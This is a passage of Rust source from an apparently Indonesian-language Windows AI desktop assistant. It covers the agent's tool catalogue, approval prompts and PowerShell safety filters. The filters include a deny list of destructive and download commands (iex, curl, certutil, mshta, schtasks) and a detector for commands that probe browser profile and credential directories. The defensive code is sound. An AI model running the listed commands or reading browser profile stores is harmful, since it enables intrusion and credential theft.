use crate::backend::clipboard::{AttachmentKind, PastedAttachment};
use crate::backend::store::StoreManager;
use crate::backend::{approval_gate, lrc, smtc, system, ui_auto, win, BackendServices};
use crate::events::{
    ApprovalRequest, PttMode, ScheduleProposal, StepProgress, UiEvent, UiSender, VoiceStepStatus,
};
use crate::logic::ask;
use crate::logic::intent::{parse_local_action, web_url_for, Intent, TimeRef};
use crate::logic::router::{
    agent_step, build_agent_system_prompt, build_dive_system_prompt, clean_markdown,
    convo_recent_for_session, convo_remember_in_session, get_session_interrupted,
    set_session_interrupted, summarize_tool_result, ActionPlan, PlanStep, RouterSurface,
};
use crate::state::{
    now_unix_ms, CalendarEvent, ClipboardEntry, FileHit, InterruptedCheckpoint, InterruptedStep,
    NotifEntry, ReminderItem, TodoItem,
};
use crate::voice::vad::{normalize_audio, trim_silence, VadFinishReason};
use crate::voice::whisper::transcribe_samples;
use chrono::{Duration as ChronoDur, Local, NaiveDateTime, TimeZone, Timelike};
use serde_json::{json, Map, Value};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

const MAX_STEPS: usize = 60;
const STEP_DELAY_MS: u64 = 180;

static LAST_SITE: OnceLock<Mutex<Option<String>>> = OnceLock::new();
fn last_site_slot() -> &'static Mutex<Option<String>> {
    LAST_SITE.get_or_init(|| Mutex::new(None))
}
fn set_last_site(site: Option<String>) {
    if let Ok(mut g) = last_site_slot().lock() {
        *g = site;
    }
}

pub const TOOLS: &[(&str, &str, &str)] = &[
    ("open_app", "{\"app\":\"string\"}", "fokuskan aplikasi yang sudah terbuka (termasuk yang diminimize ke tray) atau luncurkan jika belum terbuka (misal zapfast, phi, chrome, vscode, antigravity, discord, spotify)"),
    ("list_windows", "{}", "lihat daftar semua jendela aplikasi yang sedang terbuka di Windows"),
    ("focus_window", "{\"target\":\"string\"}", "fokuskan dan pulihkan jendela aplikasi yang sudah terbuka"),
    ("screen_inspect", "{\"max_items\":\"number?\"}", "inspeksi layar aktif: jendela terbuka + tabel elemen UI (#1, #2, ...) via UIA"),
    ("desktop_action", "{\"action\":\"click|double_click|right_click|hover|press|type|focus|scroll|drag|maximize|minimize|restore|zoom_in|zoom_out|zoom_reset|next_tab|prev_tab|new_tab|close_tab|back|forward|reload|find|key|wait|batch\",\"norm_x\":\"number?\",\"norm_y\":\"number?\",\"to_norm_x\":\"number?\",\"to_norm_y\":\"number?\",\"target\":\"string?\",\"elem_id\":\"number?\",\"text\":\"string?\",\"clear\":\"boolean?\",\"submit\":\"boolean?\",\"x\":\"number?\",\"y\":\"number?\",\"to_x\":\"number?\",\"to_y\":\"number?\",\"dir\":\"up|down|left|right?\",\"amount\":\"number?\",\"key\":\"string?\",\"actions\":\"array?\"}", "aksi UI desktop utama Vision-First (pakai norm_x/norm_y 0..1000 dari screenshot atau target via Dexter-1 CUDA; pakai action=hover untuk membuka submenu dropdown/effort; pada action=type dukung clear=true dan submit=true untuk klik+hapus+ketik+Enter dalam 1 langkah)"),
    ("dexter_point", "{\"target\":\"string\",\"act\":\"boolean?\"}", "cari koordinat visual target via Dexter-1 CUDA / Vision Cloud"),
    ("draw_guide", "{\"target\":\"string?\",\"norm_x\":\"number?\",\"norm_y\":\"number?\",\"x\":\"number?\",\"y\":\"number?\",\"w\":\"number?\",\"h\":\"number?\",\"points\":\"array?\",\"label\":\"string?\",\"detail\":\"string?\",\"kind\":\"rect|circle|pulse|arrow|underline|freehand|text?\",\"color\":\"sky|amber|emerald|rose|white?\",\"append\":\"boolean?\",\"persistent\":\"boolean?\",\"step_index\":\"number?\",\"total_steps\":\"number?\",\"auto_advance_on_click\":\"boolean?\"}", "gambar coretan/sorotan panduan click-through di layar tanpa mengklik"),
    ("clear_guide", "{}", "hapus semua coretan dan sorotan panduan di layar"),
    ("diagnose_system", "{}", "cek pemakaian CPU, RAM, disk, dan proses paling boros memori di laptop"),
    ("open_tab", "{\"site\":\"string\",\"url\":\"string?\",\"browser\":\"string?\"}", "buka atau pakai ulang tab browser (opsional pilih browser phi/chrome/zen/edge/firefox)"),
    ("volume", "{\"level\":\"number?\",\"delta\":\"number?\"}", "atur volume 0-100 atau ubah relatif"),
    ("media", "{\"action\":\"play-pause|next|previous\"}", "kontrol pemutar media"),
    ("youtube", "{\"query\":\"string\",\"browser\":\"string?\"}", "cari video di YouTube di browser target/aktif"),
    ("youtube_play", "{\"query\":\"string\",\"channel\":\"string?\",\"newest\":\"boolean?\",\"browser\":\"string?\"}", "cari dan langsung putar video YouTube di tab YouTube atau browser target"),
    ("spotify", "{\"query\":\"string\"}", "putar lagu di Spotify"),
    ("whatsapp", "{\"contact\":\"string\",\"message\":\"string\"}", "siapkan pesan WhatsApp"),
    ("calendar_list", "{\"date\":\"string?\"}", "lihat daftar agenda kalender SelaBar"),
    ("calendar_add", "{\"title\":\"string\",\"start\":\"YYYY-MM-DDTHH:MM\",\"note\":\"string?\"}", "tambah jadwal atau agenda ke kalender SelaBar"),
    ("calendar_update", "{\"id\":\"string?\",\"title\":\"string?\",\"new_title\":\"string?\",\"start\":\"string?\",\"note\":\"string?\"}", "ubah jadwal atau tempel link pada agenda yang ada"),
    ("calendar_delete", "{\"id\":\"string?\",\"title\":\"string?\"}", "hapus jadwal dari kalender (minta izin)"),
    ("type_text", "{\"text\":\"string\"}", "ketik atau tempel teks ke aplikasi aktif"),
    ("press_key", "{\"key\":\"string\"}", "kirim kombinasi tombol, misal ctrl+s"),
    ("theme", "{\"mode\":\"light|dark\"}", "ganti tema laptop Windows ke mode terang atau gelap"),
    ("search_file", "{\"query\":\"string\",\"hint\":\"download|documents|desktop?\",\"add_to_shelf\":\"boolean?\"}", "cari file secara rekursif di laptop"),
    ("read_file", "{\"path\":\"string\",\"max_chars\":\"number?\"}", "baca isi teks file lokal (txt/md/csv/json/log/docx) secara aman tanpa PowerShell"),
    ("shelf_add", "{\"path\":\"string\"}", "tambahkan path file ke shelf notch"),
    ("delete_file", "{\"query\":\"string\",\"hint\":\"download|documents|desktop?\"}", "hapus file ke Recycle Bin"),
    ("todo_list", "{}", "lihat daftar tugas to-do"),
    ("todo_add", "{\"text\":\"string\"}", "tambah satu tugas ke daftar to do di notch"),
    ("todo_done", "{\"id\":\"string?\",\"query\":\"string?\"}", "tandai tugas to-do selesai"),
    ("reminder_add", "{\"text\":\"string\",\"minutes\":\"number?\",\"start\":\"string?\",\"at\":\"number?\"}", "pasang pengingat di notch"),
    ("notifs_list", "{\"unread_only\":\"boolean?\",\"limit\":\"number?\"}", "lihat daftar notifikasi terbaru"),
    ("web_search", "{\"query\":\"string\",\"limit\":\"number?\"}", "cari info di internet secara diam-diam di latar belakang tanpa membuka browser"),
    ("web_fetch", "{\"url\":\"string\",\"max_chars\":\"number?\"}", "ambil teks bersih dari URL publik di latar belakang tanpa membuka browser"),
    ("weather", "{\"location\":\"string?\"}", "cek cuaca dan prakiraan suhu hari ini/besok tanpa membuka browser"),
    ("currency_rate", "{\"from\":\"string?\",\"to\":\"string?\",\"amount\":\"number?\"}", "cek kurs dan konversi mata uang tanpa membuka browser"),
    ("rate_usd_idr", "{}", "cek kurs USD ke IDR terkini"),
    ("memory_save", "{\"fact\":\"string\",\"category\":\"string?\"}", "simpan fakta jangka panjang tentang pengguna"),
    ("memory_delete", "{\"id\":\"string?\",\"query\":\"string?\"}", "hapus fakta memori AI"),
    ("memory_list", "{}", "lihat semua fakta di memori jangka panjang"),
    ("browser_snapshot", "{\"browser\":\"string?\",\"query\":\"string?\",\"include_text\":\"boolean?\"}", "baca elemen interaktif dan teks halaman web browser target/aktif dalam urutan visual via UIA"),
    ("browser_act", "{\"action\":\"skip_ad|click|type|key|scroll|navigate|batch\",\"browser\":\"string?\",\"target\":\"string?\",\"text\":\"string?\",\"key\":\"string?\",\"clear\":\"boolean?\",\"amount\":\"number?\",\"snapshot_after\":\"boolean?\",\"actions\":\"array?\"}", "jalankan satu atau batch aksi di browser (skip iklan, klik, ketik, scroll mouse, atau batch multi-isian + snapshot_after)"),
    ("desktop_snapshot", "{\"app\":\"string?\",\"query\":\"string?\"}", "baca elemen UI aplikasi desktop di luar browser"),
    ("desktop_act", "{\"action\":\"click|type|key|focus\",\"app\":\"string?\",\"target\":\"string?\",\"text\":\"string?\",\"key\":\"string?\"}", "klik, ketik, atau kirim shortcut ke aplikasi desktop di luar browser"),
    ("shell", "{\"cmd\":\"string\"}", "jalankan perintah PowerShell Windows di laptop (JANGAN dipakai untuk membuka app atau kontrol UI)"),
];

fn set_voice_ui(svc: &BackendServices, status: &str, text: &str, steps: Option<Vec<VoiceStepStatus>>) {
    svc.ui.send(UiEvent::VoiceState {
        gen: 0,
        status: status.to_string(),
        text: text.to_string(),
        steps,
    });
}

fn set_voice_ui_gen(
    svc: &BackendServices,
    gen: u64,
    status: &str,
    text: &str,
    steps: Option<Vec<VoiceStepStatus>>,
) {
    if gen != 0 && svc.voice.current_generation() != gen {
        return;
    }
    svc.ui.send(UiEvent::VoiceState {
        gen,
        status: status.to_string(),
        text: text.to_string(),
        steps,
    });
}

fn set_voice_ui_if_active(
    svc: &BackendServices,
    cancel: &Option<Arc<AtomicBool>>,
    status: &str,
    text: &str,
    steps: Option<Vec<VoiceStepStatus>>,
) {
    if is_cancelled(cancel) {
        return;
    }
    let gen = if cancel.is_some() {
        svc.voice.current_generation()
    } else {
        0
    };
    svc.ui.send(UiEvent::VoiceState {
        gen,
        status: status.to_string(),
        text: text.to_string(),
        steps,
    });
}

fn say_if_enabled(svc: &BackendServices, silent: bool, text: &str) {
    if silent || text.trim().is_empty() {
        return;
    }
    let s = svc.store.get_settings();
    if s.dn_voice_enabled && !s.dive_mode {
        let _ = svc.voice.speak(text);
    }
}

fn say_if_enabled_cancellable(
    svc: &BackendServices,
    silent: bool,
    cancel: &Option<Arc<AtomicBool>>,
    text: &str,
) {
    if silent || text.trim().is_empty() || is_cancelled(cancel) {
        return;
    }
    let s = svc.store.get_settings();
    if s.dn_voice_enabled && !s.dive_mode && !is_cancelled(cancel) {
        let _ = svc.voice.speak(text);
    }
}

fn add_to_shelf(svc: &BackendServices, path: &str) {
    if path.trim().is_empty() {
        return;
    }
    let mut cur: Vec<String> = serde_json::from_value(svc.store.get("shelf")).unwrap_or_default();
    cur.retain(|p| p != path);
    cur.insert(0, path.to_string());
    cur.truncate(20);
    if let Ok(v) = serde_json::to_value(&cur) {
        svc.store.set(Some(&svc.ui), "shelf", v);
    }
}

fn record_clipboard_text(svc: &BackendServices, text: &str) {
    if text.trim().is_empty() {
        return;
    }
    let mut cur: Vec<ClipboardEntry> =
        serde_json::from_value(svc.store.get("clipboardHistory")).unwrap_or_default();
    if cur.iter().any(|c| c.text == text && c.image.is_empty()) {
        return;
    }
    cur.insert(
        0,
        ClipboardEntry {
            text: text.to_string(),
            image: String::new(),
            kind: "text".to_string(),
            at: now_unix_ms(),
            read: false,
        },
    );
    cur.truncate(30);
    if let Ok(v) = serde_json::to_value(&cur) {
        svc.store.set(Some(&svc.ui), "clipboardHistory", v);
    }
}

async fn request_user_approval(
    svc: &BackendServices,
    tool: &str,
    title: &str,
    detail: &str,
) -> bool {
    let (id, rx) = svc.approval.register();
    let ts = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let req = ApprovalRequest {
        id: id.clone(),
        tool: tool.to_string(),
        source: "SelaBar AI".to_string(),
        title: title.to_string(),
        detail: detail.to_string(),
        cwd: String::new(),
        ts,
        ..Default::default()
    };
    let s = svc.store.get_settings();
    if s.dn_extras_ai && !s.dnd {
        approval_gate::play_approval_chime();
    }
    svc.ui.send(UiEvent::AiApprovalRequested(req));
    let allowed = approval_gate::await_decision(&svc.approval, id.clone(), rx, 45).await;
    svc.ui.send(UiEvent::AiApprovalDismissed { id });
    allowed
}

pub async fn request_ask_inline_approval(
    svc: &BackendServices,
    run_id: u64,
    tool: &str,
    title: &str,
    detail: &str,
) -> bool {
    let (id, rx) = svc.approval.register();
    let ts = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let req = ApprovalRequest {
        id: id.clone(),
        tool: tool.to_string(),
        source: "SelaBar AI".to_string(),
        title: title.to_string(),
        detail: detail.to_string(),
        cwd: String::new(),
        ts,
        ..Default::default()
    };
    let s = svc.store.get_settings();
    if s.dn_extras_ai && !s.dnd {
        approval_gate::play_approval_chime();
    }
    svc.ask_ctrl.set_pending_approval(Some(id.clone()));
    svc.ui.send(UiEvent::AskInlineApproval { run_id, req });
    let allowed = approval_gate::await_decision(&svc.approval, id.clone(), rx, 60).await;
    svc.ask_ctrl.set_pending_approval(None);
    svc.ui.send(UiEvent::AiApprovalDismissed { id });
    allowed
}

fn friendly_step_label(step: &PlanStep) -> String {
    let g = |k: &str| step.args.get(k).and_then(|v| v.as_str()).unwrap_or("");
    match step.tool.as_str() {
        "diagnose_system" => "diagnose_system (CPU / RAM / Disk)".to_string(),
        "open_app" => format!("open_app {}", g("app")),
        "open_tab" => format!(
            "open_tab {}",
            if !g("site").is_empty() {
                g("site")
            } else {
                g("url")
            }
        ),
        "volume" => {
            if let Some(l) = step.args.get("level").and_then(|v| v.as_i64()) {
                format!("volume {}%", l)
            } else {
                "volume".to_string()
            }
        }
        "media" => format!("media {}", g("action")),
        "youtube" | "youtube_play" => format!("youtube \"{}\"", g("query")),
        "spotify" => format!("spotify \"{}\"", g("query")),
        "whatsapp" => format!("whatsapp -> {}", g("contact")),
        "calendar_list" => "calendar_list".to_string(),
        "calendar_add" => format!("calendar_add \"{}\"", g("title")),
        "calendar_update" => {
            let lbl = if !g("title").is_empty() { g("title") } else { g("id") };
            format!("calendar_update \"{}\"", lbl)
        }
        "calendar_delete" => {
            let lbl = if !g("title").is_empty() { g("title") } else { g("id") };
            format!("calendar_delete \"{}\"", lbl)
        }
        "type_text" => format!(
            "type_text \"{}\"",
            g("text").chars().take(28).collect::<String>()
        ),
        "press_key" => format!("press_key {}", g("key")),
        "theme" => format!("theme {}", g("mode")),
        "search_file" => format!("search_file \"{}\"", g("query")),
        "read_file" => {
            let p = g("path");
            let name = std::path::Path::new(&p)
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or(p);
            format!("read_file \"{}\"", name)
        }
        "shelf_add" => {
            let p = g("path");
            let name = std::path::Path::new(&p)
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or(p);
            format!("shelf_add \"{}\"", name)
        }
        "delete_file" => format!("delete_file \"{}\"", g("query")),
        "todo_list" => "todo_list".to_string(),
        "todo_add" => format!("todo_add \"{}\"", g("text")),
        "todo_done" => {
            let lbl = if !g("query").is_empty() { g("query") } else { g("id") };
            format!("todo_done \"{}\"", lbl)
        }
        "reminder_add" => format!("reminder_add \"{}\"", g("text")),
        "notifs_list" => "notifs_list".to_string(),
        "web_search" => format!("web_search \"{}\"", g("query").chars().take(28).collect::<String>()),
        "web_fetch" => format!("web_fetch \"{}\"", g("url").chars().take(32).collect::<String>()),
        "weather" => {
            if g("location").is_empty() {
                "weather".to_string()
            } else {
                format!("weather \"{}\"", g("location"))
            }
        }
        "currency_rate" => {
            let from = if g("from").is_empty() { "USD" } else { g("from") };
            let to = if g("to").is_empty() { "IDR" } else { g("to") };
            format!("currency_rate {}->{}", from.to_uppercase(), to.to_uppercase())
        }
        "rate_usd_idr" => "rate_usd_idr".to_string(),
        "selabar_integration" => format!("selabar_integration ({})", g("action")),
        "memory_save" => format!("memory_save \"{}\"", g("fact").chars().take(28).collect::<String>()),
        "memory_delete" => {
            let lbl = if !g("query").is_empty() { g("query") } else { g("id") };
            format!("memory_delete \"{}\"", lbl)
        }
        "memory_list" => "memory_list".to_string(),
        "browser_snapshot" => {
            if g("query").is_empty() {
                "browser_snapshot".to_string()
            } else {
                format!("browser_snapshot \"{}\"", g("query"))
            }
        }
        "browser_act" => {
            let act = g("action");
            if act == "batch" {
                let n = step
                    .args
                    .get("actions")
                    .and_then(|v| v.as_array())
                    .map(|a| a.len())
                    .unwrap_or(0);
                format!("browser_act batch ({} aksi)", n)
            } else {
                let tgt = g("target");
                if tgt.is_empty() {
                    format!("browser_act {}", act)
                } else {
                    format!("browser_act {} \"{}\"", act, tgt)
                }
            }
        }
        "desktop_snapshot" => {
            if g("app").is_empty() {
                "desktop_snapshot".to_string()
            } else {
                format!("desktop_snapshot \"{}\"", g("app"))
            }
        }
        "desktop_act" => {
            let act = g("action");
            let lbl = if !g("target").is_empty() {
                g("target")
            } else if !g("key").is_empty() {
                g("key")
            } else {
                g("app")
            };
            format!("desktop_act {} \"{}\"", act, lbl)
        }
        "list_windows" => "list_windows".to_string(),
        "focus_window" => format!("focus_window \"{}\"", g("target")),
        "screen_inspect" => "screen_inspect".to_string(),
        "desktop_action" => {
            let act = g("action");
            let tgt = g("target");
            if tgt.is_empty() {
                format!("desktop_action {}", act)
            } else {
                format!("desktop_action {} \"{}\"", act, tgt)
            }
        }
        "draw_guide" => format!(
            "draw_guide {}",
            if !g("label").is_empty() { g("label") } else { g("target") }
        ),
        "clear_guide" => "clear_guide".to_string(),
        "inspect_ui_table" => "inspect_ui_table".to_string(),
        "background_act" => format!("background_act {}", g("action")),
        "dexter_point" => format!("dexter_point \"{}\"", g("target")),
        "shell" => g("cmd").trim().to_string(),
        _ => step.tool.clone(),
    }
}

fn split_outside_quotes(s: &str, delim: char) -> Option<Vec<&str>> {
    let mut parts = Vec::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut start = 0usize;
    let mut chars = s.char_indices().peekable();
    while let Some((idx, ch)) = chars.next() {
        match ch {
            '\'' if !in_double => {
                if in_single {
                    if let Some(&(_, '\'')) = chars.peek() {
                        chars.next();
                        continue;
                    }
                    in_single = false;
                } else {
                    in_single = true;
                }
            }
            '"' if !in_single => {
                if in_double {
                    if let Some(&(_, '"')) = chars.peek() {
                        chars.next();
                        continue;
                    }
                    in_double = false;
                } else {
                    in_double = true;
                }
            }
            c if c == delim && !in_single && !in_double => {
                parts.push(&s[start..idx]);
                start = idx + c.len_utf8();
            }
            _ => {}
        }
    }
    if in_single || in_double {
        return None;
    }
    parts.push(&s[start..]);
    Some(parts)
}

fn strip_benign_stderr_null_redirects(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut in_single = false;
    let mut in_double = false;
    let mut i = 0usize;

    while i < bytes.len() {
        let ch = s[i..].chars().next().unwrap();
        let ch_len = ch.len_utf8();
        match ch {
            '\'' if !in_double => {
                in_single = !in_single;
                out.push(ch);
                i += ch_len;
                continue;
            }
            '"' if !in_single => {
                in_double = !in_double;
                out.push(ch);
                i += ch_len;
                continue;
            }
            _ => {}
        }

        if !in_single && !in_double && bytes[i..].starts_with(b"2>") {
            let mut j = i + 2;
            while j < bytes.len() && bytes[j] == b' ' {
                j += 1;
            }
            let rest = &s[j..];
            let rest_low = rest.to_lowercase();
            let matched_len = if rest_low.starts_with("$null") {
                Some(5usize)
            } else if rest_low.starts_with("nul") {
                Some(3usize)
            } else {
                None
            };
            if let Some(tok_len) = matched_len {
                let after = j + tok_len;
                let boundary_ok = after >= bytes.len()
                    || matches!(bytes[after], b' ' | b'\t' | b'|' | b';');
                if boundary_ok {
                    out.push(' ');
                    i = after;
                    continue;
                }
            }
        }

        out.push(ch);
        i += ch_len;
    }
    out
}

fn is_safe_shell_pipeline(cmd: &str) -> bool {
    let cleaned = strip_benign_stderr_null_redirects(cmd);
    let trimmed = cleaned.trim();
    if trimmed.is_empty() || trimmed.len() > 1000 {
        return false;
    }
    if trimmed.contains(['\n', '\r', ';', '`', '&', '>', '<'])
        || trimmed.contains("$(")
        || trimmed.contains("@(")
    {
        return false;
    }
    let low = trimmed.to_lowercase();
    const DANGEROUS: &[&str] = &[
        "remove-",
        "rm ",
        "del ",
        "erase ",
        "rmdir",
        "rd ",
        "mv ",
        "move-",
        "move ",
        "copy-",
        "cp ",
        "ren ",
        "rename-",
        "set-",
        "new-",
        "clear-",
        "out-file",
        "add-content",
        "export-",
        "tee-object",
        "stop-",
        "kill",
        "taskkill",
        "start-process",
        "start-service",
        "start-job",
        "start-bitstransfer",
        "start-transcript",
        "::start(",
        "saps ",
        "invoke-",
        "iex",
        "iwr",
        "irm",
        "curl",
        "wget",
        "winget",
        "choco",
        "scoop",
        "npm ",
        "pip ",
        "cargo ",
        "reg ",
        "shutdown",
        "restart-",
        "format-",
        "diskpart",
        "sc ",
        "net ",
        "icacls",
        "takeown",
        "schtasks",
        "attrib",
        "-comobject",
        "rundll32",
        "regsvr32",
        "mshta",
        "certutil",
        "bitsadmin",
        "powershell",
        "pwsh",
        "cmd ",
        "cmd.",
        "wscript",
        "cscript",
    ];
    for d in DANGEROUS {
        if *d == "format-" {
            let safe_fmt = low.replace("format-table", "").replace("format-list", "");
            if safe_fmt.contains("format-") {
                return false;
            }
        } else if low.contains(d) {
            return false;
        }
    }

    const SAFE_PREFIXES: &[&str] = &[
        "get-",
        "gci",
        "select-object",
        "select ",
        "where-object",
        "where ",
        "sort-object",
        "sort ",
        "measure-object",
        "measure ",
        "format-table",
        "ft",
        "format-list",
        "fl",
        "out-string",
        "test-path",
        "resolve-path",
        "split-path",
        "join-path",
        "systeminfo",
        "ipconfig",
        "whoami",
        "tasklist",
        "dir",
        "ls",
        "hostname",
        "wmic ",
        "ver",
        "echo ",
        "write-output",
        "where.exe",
        "findstr",
        "select-string",
        "sls",
        "type ",
        "cat ",
        "gc",
        "start-sleep",
        "sleep ",
        "timeout ",
        "$os",
        "$env:",
        "$psversiontable",
        "[environment]::",
    ];

    let Some(stages) = split_outside_quotes(&low, '|') else {
        return false;
    };
    if stages.is_empty() {
        return false;
    }
    for (idx, raw_stage) in stages.iter().enumerate() {
        let mut stage = raw_stage.trim();
        if idx == 0 && stage.starts_with('(') && stage.contains(')') {
            stage = stage.trim_start_matches('(').trim_start();
        }
        if stage.is_empty() {
            return false;
        }
        if stage.contains('{') || stage.contains('}') {
            // Allow read-only filter scriptblocks strictly inside Where-Object / Select-Object,
            // never ForEach-Object (%) and never containing method calls `(` or `::`.
            let is_filter_stage = stage.starts_with("where-object")
                || stage.starts_with("where ")
                || stage.starts_with("select-object")
                || stage.starts_with("select ");
            if !is_filter_stage || stage.contains('(') || stage.contains("::") {
                return false;
            }
        }
        let ok = SAFE_PREFIXES.iter().any(|p| {
            if !stage.starts_with(p) {
                return false;
            }
            if matches!(
                *p,
                "dir" | "ls" | "ver" | "gci" | "gc" | "ft" | "fl" | "sls" | "whoami" | "hostname"
            ) {
                stage.len() == p.len()
                    || stage[p.len()..].starts_with(|c: char| {
                        c.is_whitespace() || matches!(c, '|' | '\\' | '/' | '.')
                    })
            } else {
                true
            }
        });
        if !ok {
            return false;
        }
    }
    true
}

pub fn is_read_only_shell(cmd: &str) -> bool {
    let trimmed = cmd.trim();
    if trimmed.is_empty() || trimmed.len() > 1000 || trimmed.contains(['\n', '\r']) {
        return false;
    }
    let Some(raw_parts) = split_outside_quotes(trimmed, ';') else {
        return false;
    };
    let parts: Vec<&str> = raw_parts
        .into_iter()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .collect();
    if parts.is_empty() {
        return false;
    }
    parts.into_iter().all(is_safe_shell_pipeline)
}

fn is_powershell_ui_hack(cmd: &str) -> bool {
    let low = cmd.to_ascii_lowercase();
    // Always reject direct COM / .NET GUI & UI-automation hacks regardless of sub-method.
    if [
        "wscript.shell",
        "system.windows.forms",
        "system.windows.automation",
        "uiautomationclient",
        "uiautomationtypes",
        "[windows.forms",
        ".appactivate(",
        ".sendkeys(",
        ".sendwait(",
        "sendwait(",
    ]
    .iter()
    .any(|kw| low.contains(kw))
    {
        return true;
    }

    let has_inline_net = low.contains("add-type")
        || low.contains("using system")
        || low.contains("dllimport");
    if !has_inline_net {
        return false;
    }
    [
        "user32",
        "setforegroundwindow",
        "showwindow",
        "switchtothiswindow",
        "bringwindowtotop",
        "setactivewindow",
        "mouse_event",
        "keybd_event",
        "sendinput",
        "sendkeys",
        "setcursorpos",
        "getcursorpos",
        "enumwindows",
        "findwindow",
        "getforegroundwindow",
        "getwindowrect",
        "postmessage",
        "sendmessage",
        "windows.forms",
        "drawing.graphics",
        "drawing.bitmap",
        "copyfromscreen",
        "getdc",
        "bitblt",
    ]
    .iter()
    .any(|kw| low.contains(kw))
}

/// Detects shell commands attempting to inspect or read inside browser installation OR browser
/// user-data/profile directories (e.g. `C:\Program Files\Phi Browser\resources`,
/// `$env:LOCALAPPDATA\Google\Chrome\User Data\Local State`, Chrome, Edge, Firefox, Zen, Brave, `app.asar`).
pub(crate) fn is_browser_install_probe(cmd: &str) -> bool {
    let norm = cmd.to_ascii_lowercase().replace('/', "\\");
    const INSTALL_OR_PROFILE_DIRS: &[&str] = &[
        "program files\\phi browser",
        "program files (x86)\\phi browser",
        "\\programs\\phi browser",
        "program files\\google\\chrome",
        "program files (x86)\\google\\chrome",
        "\\google\\chrome\\application",
        "\\google\\chrome\\user data",
        "\\google\\chrome\\local state",
        "program files\\microsoft\\edge",
        "program files (x86)\\microsoft\\edge",
        "\\microsoft\\edge\\application",
        "\\microsoft\\edge\\user data",
        "program files\\mozilla firefox",
        "program files (x86)\\mozilla firefox",
        "\\mozilla\\firefox\\profiles",
        "program files\\zen browser",
        "program files (x86)\\zen browser",
        "\\programs\\zen browser",
        "\\zen\\profiles",
        "\\phi browser\\user data",
        "program files\\bravesoftware\\brave-browser",
        "program files (x86)\\bravesoftware\\brave-browser",
        "\\bravesoftware\\brave-browser\\user data",
        "program files\\vivaldi",
        "\\vivaldi\\user data",
        "program files\\opera",
        "\\programs\\opera",
        "\\opera software\\",
    ];
    if INSTALL_OR_PROFILE_DIRS.iter().any(|p| norm.contains(p)) {
        return true;
    }
    let mentions_env_prog = norm.contains("programfiles");
    let mentions_env_appdata = norm.contains("localappdata")
        || norm.contains("appdata\\local")
        || norm.contains("appdata\\roaming")
        || norm.contains("$env:appdata");
    let mentions_browser = [
        "phi browser",
        "phi.exe",
        "google\\chrome",
        "microsoft\\edge",
        "mozilla firefox",
        "mozilla\\firefox",
        "zen browser",
        "brave-browser",
        "bravesoftware",
        "vivaldi",
        "opera",
    ]
    .iter()
    .any(|b| norm.contains(b));
    let mentions_browser_parent_in_appdata = mentions_env_appdata
        && [
            "\\google",
            "\\mozilla",
            "\\zen",
            "\\phi",
            "\\brave",
            "\\vivaldi",
            "\\opera",
            "\\chrome",
            "\\edge",
        ]
        .iter()
        .any(|p| norm.contains(p));
    let mentions_profile_cli_flag = (norm.contains("--profile-directory")
        || norm.contains("--user-data-dir")
        || norm.contains("-profilemanager"))
        && [
            "chrome", "msedge", "edge", "firefox", "brave", "phi", "zen", "vivaldi", "opera",
        ]
        .iter()
        .any(|b| norm.contains(b));
    let mentions_bundle_or_profile = norm.contains("app.asar")
        || norm.contains("\\resources")
        || norm.contains("local state")
        || norm.contains("user data")
        || norm.contains("profiles.ini");
    (mentions_env_prog && mentions_browser)
        || (mentions_env_appdata && mentions_browser)
        || mentions_browser_parent_in_appdata
        || mentions_profile_cli_flag
        || (mentions_browser && mentions_bundle_or_profile)
}

/// Returns true only when the user's utterance explicitly requests filesystem/folder/file,
/// download, package install, coding/build, or terminal/system-admin operations that genuinely
/// justify running PowerShell in Live Voice mode.
pub(crate) fn prompt_explicitly_needs_shell(user_text: &str) -> bool {
    let low = user_text.trim().to_ascii_lowercase();
    if low.is_empty() {
        return false;
    }
    if low.contains(":\\") || low.contains(":/") {
        return true;
    }
    const EXPLICIT_TERMINAL_TOOLS: &[&str] = &[
        "powershell",
        "terminal",
        "command prompt",
        "cmd",
        "winget",
        "choco",
        "scoop",
        "pip ",
        "npm ",
        "pnpm ",
        "yarn ",
        "cargo ",
        "git ",
        "python ",
        "node ",
        "docker",
    ];
    let names_terminal_tool = EXPLICIT_TERMINAL_TOOLS.iter().any(|c| low.contains(c));
    if names_terminal_tool {
        return true;
    }

    // Pure UI clicks/taps/browser-tab navigation (e.g. "klik tombol download", "klik download di kanan atas",
    // "klik install", "buka tab download di chrome") must ALWAYS stay Vision-First without PowerShell.
    let looks_ui_click_or_tab = [
        "klik ",
        "click ",
        "pencet ",
        "tekan ",
        "tap ",
        "tab download",
        "halaman download",
        "menu download",
        "tombol download",
        "button download",
        "link download",
        "ikon download",
        "tombol install",
        "button install",
        "tombol instal",
    ]
    .iter()
    .any(|p| low.contains(p));
    if looks_ui_click_or_tab
        && !low.contains("folder")
        && !low.contains("direktori")
        && !low.contains("directory")
    {
        return false;
    }

    const EXPLICIT_SHELL_CUES: &[&str] = &[
        "folder",
        "direktori",
        "directory",
        "folder desktop",
        "di folder desktop",
        "file di desktop",
        "cari di desktop",
        "isi desktop",
        "simpan ke desktop",
        "ke folder desktop",
        "download file",
        "downloads",
        "unduh file",
        "unduh dari",
        "download dari",
        "download video",
        "download lagu",
        "download pdf",
        "download gambar",
        "tolong download",
        "coba download",
        "tolong unduh",
        "coba unduh",
        "cari di download",
        "di download",
        "ke download",
        "dokumen",
        "documents",
        "drive ",
        "partisi",
        "cek disk",
        "ruang disk",
        "kapasitas disk",
        "disk space",
        "disk usage",
        "disk c",
        "disk d",
        "salin file",
        "copy file",
        "pindahkan file",
        "pindahin file",
        "move file",
        "rename ",
        "ganti nama file",
        "zip",
        "unzip",
        "ekstrak",
        "extract",
        "kompres",
        "buat file",
        "bikin file",
        "create file",
        "buat folder",
        "bikin folder",
        "create folder",
        "hapus file",
        "delete file",
        "hapus folder",
        "delete folder",
        "cari file",
        "find file",
        "search file",
        "cari folder",
        "find folder",
        "search folder",
        "isi folder",
        "daftar folder",
        "list folder",
        "buka folder",
        "open folder",
